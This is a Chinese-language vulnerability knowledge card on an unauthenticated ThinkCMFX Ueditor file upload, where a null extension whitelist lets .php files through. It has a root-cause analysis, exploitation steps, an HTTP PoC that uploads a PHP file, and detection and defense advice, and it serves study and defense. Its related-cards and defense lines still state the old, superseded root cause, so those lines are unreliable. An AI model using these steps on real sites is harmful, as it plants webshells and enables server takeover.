---
id: web-generic-file-upload-thinkcmfx-ueditor-uploadsetting-null-exts-checkext-bypass
title: ThinkCMFX 前台 Ueditor 任意文件上传：upload_setting 各类型配置为数组被直接传入 explode 返回 null，checkExt 空白名单直接放行 php 后缀
type: scenario
domain: web
path: web/generic/file-upload
technique: thinkcmfx-ueditor-null-exts-checkext-bypass
tags:
- php
- thinkcmf
- thinkphp
- ueditor
- file-upload
- unrestricted-upload
- webshell
- checkext
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1246
  verified_at: '2026-12-14T12:16:36+08:00'
  notes: 已对照原文全文与全部30张图核对：UeditorController 分发 uploadimage→_ueditor_upload、$upload_setting 各类型为数组（图21 调试值 image=>[2]，同级 upload_max_filesize 为按后缀索引数组，$allowed_exts 调试值为 null）、explode(',', $upload_setting[$filetype]) 返回 null、config exts=>null、checkExt empty(exts)?true（图24/25）、getSaveName 保留 .php（图26）、save→move_uploaded_file 落盘（图27/28）、图30 返回 SUCCESS 与 5dbea75e5e811.php URL，均与原文一致。修正根因表述：原卡『upload_setting 缺失/后缀未命中』与调试截图不符，实为 filetype 配置值是数组，explode 收数组返回 null；标题、一句话结论、原理、触发条件、边界已同步修正，KB 与 staging 一致。fetch 漏洞 skip 为 merge，已验证卡 web-php-framework-thinkcmf-fetch-content-rce 确覆盖同一链，成立。上传漏洞原文未标注受影响版本区间，affected_versions 省略正确；无 CVE。4 个关联卡存在；dedup 最高候选为卡片自身，dup-scan 无涉及本卡的 pair；无 sources 字段，domain=web 与 path 首段一致，未含赛事名称。未复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-thinkcmfx-ueditor-uploadsetting-null-exts-checkext-bypass/
draft: false
kb_aliases:
- ThinkCMFX 任意文件上传
- Ueditor uploadimage 上传 php
- ThinkCMF getshell
- checkExt 空白名单放行
- exts null 上传绕过
- Asset/Ueditor upload
---

## 一句话结论

ThinkCMFX 前台 `Asset/Ueditor` 控制器的 `uploadimage` 等动作把 `sp_get_upload_setting()` 返回的对应 filetype 配置数组直接传给 `explode(',')` 作为 `$config['exts']`；PHP 中 `explode()` 第二参数为数组时返回 null（截图调试值 `$allowed_exts: null`），ThinkPHP `Upload::checkExt()` 对空 `exts` 直接返回 true，于是任意扩展名（含 php）都能通过检查，配合 `getSaveName` 保留原后缀与 `move_uploaded_file` 落盘，未登录即可上传 webshell 并执行。

## 原理

- **入口**：前台 `UeditorController::upload()` 按 `action` 分发 `config/uploadimage/uploadscrawl/uploadvideo/uploadfile` 到 `_ueditor_upload($filetype)`，前台路由形如 `index.php?g=Asset&m=Ueditor&a=upload&action=uploadimage`，无需登录。
- **白名单为 null**：`_ueditor_upload()` 中 `$file_extension = sp_get_file_extension($_FILES['upfile']['name'])`（如 `php`），随后 `$allowed_exts = explode(',', $upload_setting[$filetype])`。该版本 `sp_get_upload_setting()` 返回的各 filetype 值是数组（调试截图显示 `image => [2]`，同级 `upload_max_filesize` 为按后缀索引的数组），`explode()` 收到数组参数时告警并返回 null，因此 `$config['exts']` 被设为 null——与上传后缀是否在配置中无关。
- **checkExt 空值放行**：ThinkPHP `Upload` 类的 `checkExt($ext)` 实现为 `return empty($this->config['exts']) ? true : in_array(strtolower($ext), $this->exts);`——`exts` 为空/ null 时不校验后缀，直接返回 true。
- **后缀保留与落盘**：`getSaveName()` 在 `saveExt` 为空时取原文件后缀 `$file['ext']`，生成 `uniqid().'.php'`；`save()` 以 `rootPath + savepath + savename` 调 `move_uploaded_file`，文件落在 `data/upload/ueditor/<date>/<uniqid>.php`。
- **成立原因**：配置结构（filetype 值为数组）使 `explode()` 返回 null，与上传类“空即不检查”的语义叠加，形成 fail-open；ThinkPHP 的图片严格检测只对 gif/jpg/jpeg/bmp/png/swf 等图片后缀执行，php 后缀不进入 `getimagesize` 分支，因此不会被拦。
- **返回**：上传成功时返回 JSON `{"state":"SUCCESS","url":"...<uniqid>.php","title":"test.php","original":"test.php"}`，url 即 webshell 路径。

## 触发条件

- 目标为 ThinkCMFX（基于 ThinkPHP 3.2.3 的 ThinkCMF 版本），`Asset/Ueditor` 前台控制器可访问且未做鉴权。
- 该版本 `_ueditor_upload()` 将 filetype 配置数组直接传入 `explode(',')`，使 `exts` 为 null（与上传后缀是否在配置中无关）；上传目录位于 Web 根下且允许 PHP 解析。
- 请求可通过 `upfile` 字段提交任意文件名的 multipart 文件。

## 利用步骤

1. 访问 `index.php?g=Asset&m=Ueditor&a=upload&action=config` 确认 Ueditor 接口存在。
2. 构造 multipart 请求：`action=uploadimage`、字段 `upfile`，文件名 `test.php`，Content-Type 伪装 `image/png`，内容为 `<?php phpinfo();?>`。
3. 读取响应 JSON 中的 `url`（如 `/thinkcmfx/data/upload/ueditor/20191103/5dbea75e5e811.php`）。
4. 访问该 URL 确认 PHP 执行，再替换为一句话/加密 webshell 连接。

## PoC

```http
POST /thinkcmfx/index.php?g=Asset&m=Ueditor&a=upload&action=uploadimage HTTP/1.1
Host: target
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="upfile"; filename="test.php"
Content-Type: image/png

<?php phpinfo();?>
------WebKitFormBoundary--
```

```json
{"state":"SUCCESS","url":"\thinkcmfx\data\upload\ueditor\20191103\5dbea75e5e811.php","title":"test.php","original":"test.php"}
```

## 变体与关联

- 变体：`action=uploadfile`/`uploadvideo` 等其它 filetype 同样走 `_ueditor_upload`；后缀可换 `phtml`/`php5` 等（取决于解析配置）。
- 关联：[[web-php-framework-thinkcmf-fetch-content-rce]]（同产品另一前台 getshell 入口：fetch 模板内容注入，二者可互相替代）。
- 关联：[[web-generic-file-upload-php-uploadfile-exts-allowexts-set-ignored]]（同为 ThinkPHP 上传类 checkExt 空白名单放行，但根因是 `__set` 丢弃 exts 键；本卡根因是 ThinkCMF 的 upload_setting 未命中导致 exts 为 null）。
- 关联：[[web-generic-file-upload-ueditor-filepathformat-traversal]]、[[web-generic-file-upload-ueditor-default-whitelist-xml-xss]]（其他 Ueditor 上传缺陷）。
- 边界：若 `upload_setting[$filetype]` 为逗号分隔字符串（如自定义配置改回字符串形态）则 `exts` 非空、checkExt 正常拦截；上传目录禁 PHP 解析或非 Web 根时需结合文件包含/下载。

## 检测与防御

- 检测：前台 `g=Asset&m=Ueditor&a=upload` 请求中 `upfile` 文件名为 `.php` 等脚本后缀、Content-Type 伪装图片；响应 JSON 返回的 `url` 以 `.php` 结尾；上传目录短时间出现 `uniqid.php` 形态文件。
- 防御：`upload_setting` 对未列出的扩展名返回空数组而非 null，或上传前强制 `in_array` 白名单校验；`checkExt` 改为“白名单为空即拒绝”（fail-closed）；上传文件重命名为安全后缀、存储于 Web 根外；上传目录关闭 PHP 解析；删除或下线前台 Ueditor 控制器未使用的 action。
